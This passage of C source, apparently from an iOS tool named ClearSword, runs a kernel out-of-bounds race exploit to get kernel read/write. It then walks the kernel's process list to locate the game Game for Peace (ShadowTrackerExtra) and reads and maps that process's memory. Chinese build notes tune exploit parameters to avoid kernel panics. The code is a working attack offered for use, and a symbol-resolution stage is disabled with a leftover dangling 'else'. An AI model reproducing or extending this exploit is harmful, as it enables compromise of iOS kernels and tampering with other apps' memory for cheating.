    LOG_K("  object=0x%llx  objoff=0x%llx  entryoff=0x%llx  ref=%u",
          (unsigned long long)obj.address,
          (unsigned long long)obj.objectOffset,
          (unsigned long long)obj.entryOffset,
          (unsigned)obj.refCount);
}

int clearsword_run(void) {
    ds_log_open_file();

    /* 版本标记：一眼确认装的是哪个包 */
    LOG_K("################ BUILD 61 ################");
    LOG_K("# build: 61  cs-min  oob=0xf00 spin=2M retry=8 mapfail=exit  no-xpf/no-stageG");
    LOG_K("# 精简版：只保留 OOB->KRW->proc->vm_map->GWorld 链路，其余模块已裁掉");
    LOG_K("# fix15: 回退 BUILD59 的 iov 平移与 offset 轮换，回到 BUILD55 固定窗口");
    LOG_K("# fix14: iov_base/文件offset 跟着 oob_offset 移动（BUILD58 四次 4/4 崩：offset 越大写量越大）");
    LOG_K("# fix13: oob_offset 4 选 1 轮换（窗口大小固定 0xf00，多次运行叠加覆盖整页）");
    LOG_K("# fix12: oob_size 0x3f00->0x1700（BUILD56 四次 4/4 崩；二分法找安全窗口）");
    LOG_K("# fix11: oob_size 0xf00->0x3f00（窗口覆盖率 23%->98%；11 次实测实际只读到 1.6~3.7% 内存）");
    LOG_K("# fix10: 单轮 map 预算 100000->200000（BUILD54 三次 10 万次=300页/7.3%覆盖，0/3 命中）");
    LOG_K("# fix9: 单轮 map 预算 20000->100000（BUILD53 五次实测 0.06% 换页率，20000 只覆盖 46~219KB）");
    LOG_K("# fix8: 单轮 mach_vm_map 预算（BUILD52 五次真机 5/5 都在 OOB 阶段 panic）");
    LOG_K("# fix7: give_up 从进程级死刑改为轮次级信号（free 线程常驻 + 每轮 gate reset）");
    LOG_K("#       卡点 A 根因：写原语入口被 give_up 静默短路，日志无任何 cs_write 错误行");
    LOG_K("# features: lara vm.m 移植（vmgetptr + vmcreateshmemwithobj）");
    LOG_K("#         + 多页窗口读 vm_map_window / vm_read_remote");
    LOG_K("#         + 阶段 G：游戏 Mach-O 头 + LC_SEGMENT_64 段表");
    LOG_K("# new: 全量日志落文件 Documents/ClearSword_run.log");
    LOG_K("# new: 日志可长按全选复制（发给作者用）");
    LOG_K("# fix4: ds_xpaci 改成 47 位 VA（t1sz_boot=0x11），修 task->map 解成 0xffff7f... 的问题");
    LOG_K("# fix5: entry 读写窗口 0x38->0x30（vm_map_entry 只有 0x50，旧写法越界触发 zone panic）");
    LOG_K("# fix6: OOB 期间暂停文件日志，恢复竞态时序（连续 3 次 OOB 写偏重启）");
    LOG_K("# fix1: vm_map links.next=+0x08（build27 读的 +0x00 是 prev，会走反并踩哨兵）");
    LOG_K("# fix2: nentries=+0x20");
    LOG_K("# fix3: VM_MIN_KERNEL_ADDRESS=0xFFFFFFDC00000000（不是 0xffffffe000000000）");
    LOG_K("# expected: '=== 最终结论 ===' 游戏用户态内存读取 = 成功 + 段表打印");
    LOG_K("# watch: 'gate reset' 的 give_up 前值应为 0；若为 1 说明上一轮被 free 线程判死过（本版已可恢复）");
    LOG_K("##########################################");
    LOG_K("日志文件: %s", ds_log_path());

    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    uint64_t start = mach_absolute_time();

    memset(&g_offsets, 0, sizeof(g_offsets));
    memset(&g_ctx, 0, sizeof(g_ctx));
    kwr_reset_fault();
    g_ctx.oob_max_attempts = 2;   /* BUILD 49: 回到 BUILD 34 的 2 轮（失败会清理，可安全重试） */
    // 2 pages
    g_ctx.target_file_size = vm_page_size * 2;
    /*
     * BUILD 58 —— 不再放大窗口，改成「每轮换一个窗口位置」。
     *
     * 三次真机已经把窗口大小这条线定死了：
     *   0xf00 = 23%  -> BUILD 53/54/55 共 11 次 0 崩
     *   0x1700 = 36% -> BUILD 57 共 3 次 3 崩
     *   0x3f00 = 98% -> BUILD 56 共 4 次 4 崩
     * 也就是说安全窗口就是 0xf00，往上一点点都会崩。
     *
     * 但 0xf00 的问题不是窗口小，而是**每次运行都只看页的同一个位置**
     * （固定 oob_offset=0x100 -> 永远读 [0x4000,0x4f00)）。
     * 11 次运行累计下来，页内覆盖率仍然是 23%，没有叠加。
     *
     * 本版把 oob_offset 在 4 个位置里随机取：
     *   0x100  -> [0x4000, 0x4f00)
     *   0x1000 -> [0x4f00, 0x5e00)
     *   0x1f00 -> [0x5e00, 0x6d00)
     *   0x2e00 -> [0x6d00, 0x7c00)
     * 每次运行的写量仍然是 0xf00（安全），但多次运行会覆盖整页。
     * 11 次随机后的页内覆盖率 = 1 - 0.75^11 ≈ 96%，而不是固定的 23%。
     *
     * 边界核对（target_file_size = 0x8000）：
     *   offset 最大 0x2e00 -> iov_len = 0x2e00 + 0xf00 = 0x3d00
     *   iov = pc_address + [0x3f00, 0x7c00) < 0x8000 ✓
     *   pread = 0x3f00+0x2e00 = 0x6d00 起读 0xf00 -> [0x6d00, 0x7c00) ✓
     */
    /*
     * ============================================================
     * BUILD 60 · STABLE BASELINE —— 这一组参数请不要再改
     * ============================================================
     * 0xf00 / 0x100 / 200000 是 11 次真机连续 0 panic 的安全点。
     *
     * 已经被真机否决的方向（BUILD 56~59，共 15 次运行）：
     *   oob_size 0x1700  -> 3/3 panic
     *   oob_size 0x3f00  -> 4/4 panic
     *   oob_offset 轮换 + 拉长 iov   -> 4/4 panic（写量随 offset 增长）
     *   oob_offset 轮换 + 平移 iov   -> 竞态失效
     *       （offset=0x100 时 iov_base 挪到 0x4000，写不再跨 cluster 边界，
     *         2001 页 0 次成功读）
     *
     * 结论：窗口大小和位置都被 cluster 边界锁死，不是参数问题。
     * 详见 BUILD56_说明.md ~ BUILD59_说明.md。
     * ============================================================
     */
    g_ctx.oob_offset = 0x100;
    g_ctx.oob_size = 0xf00;
    g_ctx.n_of_oob_pages = 2;
    LOG_K("oob window: offset=0x%llx size=0x%llx（STABLE 固定值，iov 跨 0x4000 cluster 边界）",
          (unsigned long long)g_ctx.oob_offset, (unsigned long long)g_ctx.oob_size);

    arc4random_buf(&g_ctx.random_marker, sizeof(g_ctx.random_marker));
    arc4random_buf(&g_ctx.wired_page_marker, sizeof(g_ctx.wired_page_marker));

    g_ctx.default_file_content = calloc(1, g_ctx.target_file_size);
    memset_pattern8(g_ctx.default_file_content, &g_ctx.random_marker, g_ctx.target_file_size);

    // size of read is 32 bytes
    g_ctx.getsockopt_read_data = calloc(1, 32);
    int ret = 0;

    if (offsets_init() != 0) {
        LOG_ERR("offsets_init failed");
        ret = -1;
        goto cleanup;
    }
    g_ctx.offsets = g_offsets;

    /* OOB 是物理越界竞态：读页到写回之间不能多插 syscall，
     * 否则读到的页和写回的页对不上 -> 写偏 -> panic。这里只关文件写盘，
     * 屏幕（stderr）输出保持原样。 */
    ds_log_file_set(0);
    LOG_K("OOB 期间暂停日志写盘（保持竞态时序）");

    kern_return_t kr = pe();
    ds_log_file_set(1);
    LOG_K("OOB 结束，恢复日志写盘");

    if (kr != KERN_SUCCESS) {
        LOG_ERR("pe failed: %s (%d)", mach_error_string(kr), kr);
        ret = kr;
        goto cleanup;
    }

    LOG("kernel_base: %#llx", g_ctx.kernel_base);
    LOG("kernel_slide: %#llx", g_ctx.kernel_slide);

    uint64_t end = mach_absolute_time();
    uint64_t elapsed = end - start;
    double elapsed_ms = (double)elapsed * timebase.numer / timebase.denom / 1e6;
    LOG("Time taken for KRW: %.3f ms", elapsed_ms);

    // NOTE:
    // This is not part of the original exploit
    /* ===== 物理 OOB 阶段结束，socket KRW 已永久加固，后续全部走指针追踪 ===== */
    g_ctx.krw_ready = true;
    LOG_K("krw_ready=1，物理 OOB 不再是必需路径");

    uint64_t self_proc = proc_find_self();
    LOG_K("self_proc: %#llx", (unsigned long long)self_proc);
    g_ctx.self_proc = self_proc;
    if (!self_proc) {
        LOG_ERR("拿不到 self_proc，停止");
        ret = -1;
        goto cleanup;
    }

    /* 安全诊断：只 dump 前 0x40（8 项，足够确认 p_ro），避免长输出淹没后续进度 */
    proc_dump_header(self_proc, 0x40);
    LOG_K("dump 完成，进入 proc_task 阶段");

    uint64_t self_task = proc_task(self_proc);
    LOG_K("self_task: %#llx", (unsigned long long)self_task);
    g_ctx.self_task = self_task;
    if (!self_task) {
        LOG_ERR("拿不到 self_task（p_ro 偏移需按上面的 dump 修正），先停在这里");
        ret = -1;
        goto cleanup;
    }

    /* 使用公开 offset 表里的 p_pid=0x60 / p_list.le_next=0x0，不再做危险的放射式探测 */
    LOG_K("proc 布局: p_list=0x%llx p_pid=0x%llx p_ro=0x%llx ro_task=0x%llx task_map=0x%llx",
          (unsigned long long)g_ctx.offsets.proc_p_list,
          (unsigned long long)g_ctx.offsets.proc_p_pid,
          (unsigned long long)g_ctx.offsets.proc_p_ro,
          (unsigned long long)g_ctx.offsets.proc_ro_task,
          (unsigned long long)g_ctx.offsets.task_map);

    /* ===== 找目标游戏进程：遍历内核 proc 链表（sysctl 在沙盒里会被拒） ===== */
    {
        /*
         * BUILD 45：去掉模糊兜底。
         * 上一版在游戏没运行时用 'game' 命中了系统守护进程 gamepolicyd，
         * 于是整套阶段 A~H 全跑在错误的进程上（__common/__bss 自然找不到）。
         * 现在只认和平精英的真实进程名前缀 'Shadow'，其余一律不匹配。
         */
        static const char *hints[] = {
            "ShadowTrackerExtra", "ShadowTracker", "Shadow"
        };
        const int hint_count = (int)(sizeof(hints) / sizeof(hints[0]));

        uint64_t game_proc = 0;
        const char *matched_hint = NULL;
        for (int h = 0; h < hint_count && !game_proc; h++) {
            game_proc = proc_find_by_name(hints[h]);
            if (game_proc) {
                matched_hint = hints[h];
            }
        }

        if (!game_proc) {
            LOG_ERR("没找到和平精英进程（ShadowTrackerExtra）");
            LOG_ERR("→ 游戏没在运行，或已被系统回收。请先打开游戏进大厅，再重开本 App");
            LOG_ERR("→ 本次不再继续（避免把漏洞流程跑在错误进程上）");
            g_vm_note = "游戏进程不存在";
            ret = -1;
            goto cleanup;
        }

        {
            LOG_K("匹配关键字: '%s'", matched_hint ? matched_hint : "?");
            g_ctx.target_proc = game_proc;
            uint64_t game_task = proc_task(game_proc);
            g_ctx.target_task = game_task;
            LOG_K("game: proc=%#llx task=%#llx",
                  (unsigned long long)game_proc, (unsigned long long)game_task);
            if (game_task) {
                uint64_t game_map = ds_xpaci(early_kread64(game_task + g_ctx.offsets.task_map));
                {
                    uint64_t map_raw = early_kread64(game_task + g_ctx.offsets.task_map);
                    LOG_K("game: task->map raw=0x%016llx xpaci=0x%016llx",
                          (unsigned long long)map_raw, (unsigned long long)game_map);
                }
                proc_dump(game_proc);

                /* 只读验证 SMR 解码：ipc_space 指针必须落在内核地址段 */
                uint64_t itk = task_itk_space(game_task);
                LOG_K("game: itk_space = 0x%llx", (unsigned long long)itk);
                if (itk && (itk >> 40) == 0xffffff) {
                    LOG_K("SMR decode OK (itk_space 是合法内核指针)");
                } else {
                    LOG_ERR("SMR decode 可疑: itk_space=0x%llx", (unsigned long long)itk);
                }

                /* BUILD 28：vm.m 移植（只读分级校验 → 全部通过才进写路径） */
                clearsword_vm_stage(game_map);

                /*
                 * 用 lara 的 libxpf（现成方案）解析 kernelcache 拿符号。
                 * 不再自己扫内存 / 猜偏移。首次运行会下载 ~18MB kernelcache。
                 */
                #if 0  /* BUILD 61: xpf/kernelcache 符号解析已裁掉 */
                if (xpf_bridge_init()) {
                    if (xpf_bridge_ensure_kernelcache() && xpf_bridge_start()) {
                        /*
                         * 不能调用 xpf_print_all_items()：
                         * 它把所有 finder 全跑一遍，其中 xpf_find_pmap_enter_pv
                         * 在本机 kernelcache 上返回 NULL，libxpf 未检查就解引用
                         * NULL+0x48 → SIGSEGV（崩溃日志已确认）。
                         * 只查真正需要的符号。
                         */
                        LOG_K("xpf: 逐符号查询（跳过 print_all_items）");
                        static const char *names[] = {
                            "kernelSymbol.ptov_table",
                            "kernelSymbol.gPhysBase",
                            "kernelSymbol.gVirtBase",
                            "kernelSymbol.gPhysSize",
                            "kernelConstant.pointer_mask",
                            "kernelSymbol.allproc",
                            "kernelSymbol.kernproc",
                            "kernelSymbol.rootvnode",
                        };
                        const int n = (int)(sizeof(names) / sizeof(names[0]));
                        uint64_t vals[8] = {0};
                        for (int i = 0; i < n; i++) {
                            vals[i] = xpf_bridge_resolve(names[i]);
                        }
                        LOG_K("=== xpf 关键符号 ===");
                        LOG_K("ptov_table    = 0x%llx", (unsigned long long)vals[0]);
                        LOG_K("gPhysBase     = 0x%llx", (unsigned long long)vals[1]);
                        LOG_K("gVirtBase     = 0x%llx", (unsigned long long)vals[2]);
                        LOG_K("gPhysSize     = 0x%llx", (unsigned long long)vals[3]);
                        LOG_K("pointer_mask  = 0x%llx", (unsigned long long)vals[4]);
                        LOG_K("allproc       = 0x%llx", (unsigned long long)vals[5]);
                        LOG_K("kernproc      = 0x%llx", (unsigned long long)vals[6]);
                        LOG_K("rootvnode     = 0x%llx", (unsigned long long)vals[7]);

                        /*
                         * 验证 xpf 符号可用性：
                         * vals 里是 kernelcache 的【静态地址】，运行时地址 = 静态 + slide。
                         * 读 gPhysBase / gVirtBase 的【值】，值必须合理才说明符号没解析错。
                         */
                        uint64_t slide = g_ctx.kernel_base - 0xfffffff007004000ULL;
                        LOG_K("=== slide 校验 ===");
                        LOG_K("kernel_base = 0x%llx", (unsigned long long)g_ctx.kernel_base);
                        LOG_K("slide       = 0x%llx", (unsigned long long)slide);

                        if (vals[1] && vals[2]) {
                            uint64_t gphys_addr = vals[1] + slide;
                            uint64_t gvirt_addr = vals[2] + slide;
                            uint64_t gpsz_addr = vals[3] + slide;
                            uint64_t gphys = early_kread64(gphys_addr);
                            uint64_t gvirt = early_kread64(gvirt_addr);
                            uint64_t gpsz = early_kread64(gpsz_addr);
                            LOG_K("=== gPhysBase/gVirtBase 实际值 ===");
                            LOG_K("gPhysBase @0x%llx -> 0x%llx",
                                  (unsigned long long)gphys_addr, (unsigned long long)gphys);
                            LOG_K("gVirtBase @0x%llx -> 0x%llx",
                                  (unsigned long long)gvirt_addr, (unsigned long long)gvirt);
                            LOG_K("gPhysSize @0x%llx -> 0x%llx",
                                  (unsigned long long)gpsz_addr, (unsigned long long)gpsz);

                            bool phys_ok = (gphys >= 0x800000000ULL && gphys < 0x1000000000ULL);
                            bool virt_ok = ((gvirt >> 40) == 0xffffff);
                            LOG_K("gPhysBase 合理: %s   gVirtBase 合理: %s",
                                  phys_ok ? "YES" : "NO", virt_ok ? "YES" : "NO");
                            if (phys_ok && virt_ok) {
                                LOG_K("★ gVirtBase 验证通过（gPhysBase 在 iOS 18 语义已变，vm.m 方案不需要它）");
                            }
                        } else {
                            LOG_ERR("xpf 未返回 gPhysBase/gVirtBase，无法验证");
                        }

                        /*
                         * ===== slide 交叉验证（用 proc 链表，比 gPhysBase 可靠）=====
                         * allproc 是链表头（allproc.lh_first @ +0），第一个 proc 应为 launchd(pid=1)
                         * kernproc 是结构体本体，其 p_pid 应为 0
                         * 这两个指针后面 proc_find_by_name 已经独立验证过，可以互相印证。
                         */
                        LOG_K("=== slide 交叉验证（proc 链表）===");
                        if (vals[5]) {   /* allproc */
                            uint64_t allproc_addr = vals[5] + slide;
                            uint64_t first_proc = early_kread64(allproc_addr);
                            LOG_K("allproc @0x%llx -> 0x%llx",
                                  (unsigned long long)allproc_addr,
                                  (unsigned long long)first_proc);
                            if (first_proc && (first_proc >> 40) == 0xffffff) {
                                int pid = (int)(early_kread64(first_proc + g_ctx.offsets.proc_p_pid) & 0xFFFFFFFF);
                                LOG_K("  第一个 proc pid = %d（期望 1 = launchd）%s",
                                      pid, pid == 1 ? "  ✅ slide 正确" : "  ⚠️ 可疑");
                            } else {
                                LOG_ERR("  allproc 链表头无效");
                            }
                        }
                        if (vals[6]) {   /* kernproc（结构体本体） */
                            uint64_t kernproc_addr = vals[6] + slide;
                            int kpid = (int)(early_kread64(kernproc_addr + g_ctx.offsets.proc_p_pid) & 0xFFFFFFFF);
                            LOG_K("kernproc @0x%llx p_pid = %d（期望 0）%s",
                                  (unsigned long long)kernproc_addr, kpid,
                                  kpid == 0 ? "  ✅ slide 正确" : "  ⚠️ 可疑");
                        }
                        if (vals[7]) {   /* rootvnode */
                            uint64_t rv_addr = vals[7] + slide;
                            uint64_t rv = early_kread64(rv_addr);
                            LOG_K("rootvnode @0x%llx -> 0x%llx %s",
                                  (unsigned long long)rv_addr, (unsigned long long)rv,
                                  (rv && (rv >> 40) == 0xffffff) ? "✅" : "⚠️");
                        }
                        xpf_bridge_stop();
                    } else {
                        LOG_ERR("xpf 解析失败（kernelcache 下载或加载问题）");
                    }
                }
#endif
                 else {
                    LOG_ERR("xpf_bridge 初始化失败（dylib 是否在 IPA 里？）");
                }

                /* 汇总框 */
                LOG_K("");
                LOG_K("########## 关键结果汇总 ##########");
                LOG_K("kernel_base : 0x%llx", (unsigned long long)g_ctx.kernel_base);
                LOG_K("game_proc   : 0x%llx", (unsigned long long)g_ctx.target_proc);
                LOG_K("game_task   : 0x%llx", (unsigned long long)g_ctx.target_task);
                LOG_K("itk_space   : 0x%llx", (unsigned long long)itk);
                LOG_K("ptov_table  : 见上方「候选」日志");
                LOG_K("vm 阶段     : %s", g_vm_note);
                LOG_K("日志文件    : %s", ds_log_path());
                LOG_K("##################################");
            } else {
                LOG_ERR("找到目标 proc 但取不到 task");
            }
        }
    }

cleanup:
    free(g_ctx.shared);
    free(g_ctx.default_file_content);
    free(g_ctx.getsockopt_read_data);
    free(g_ctx.executable_name);
    return ret;
}
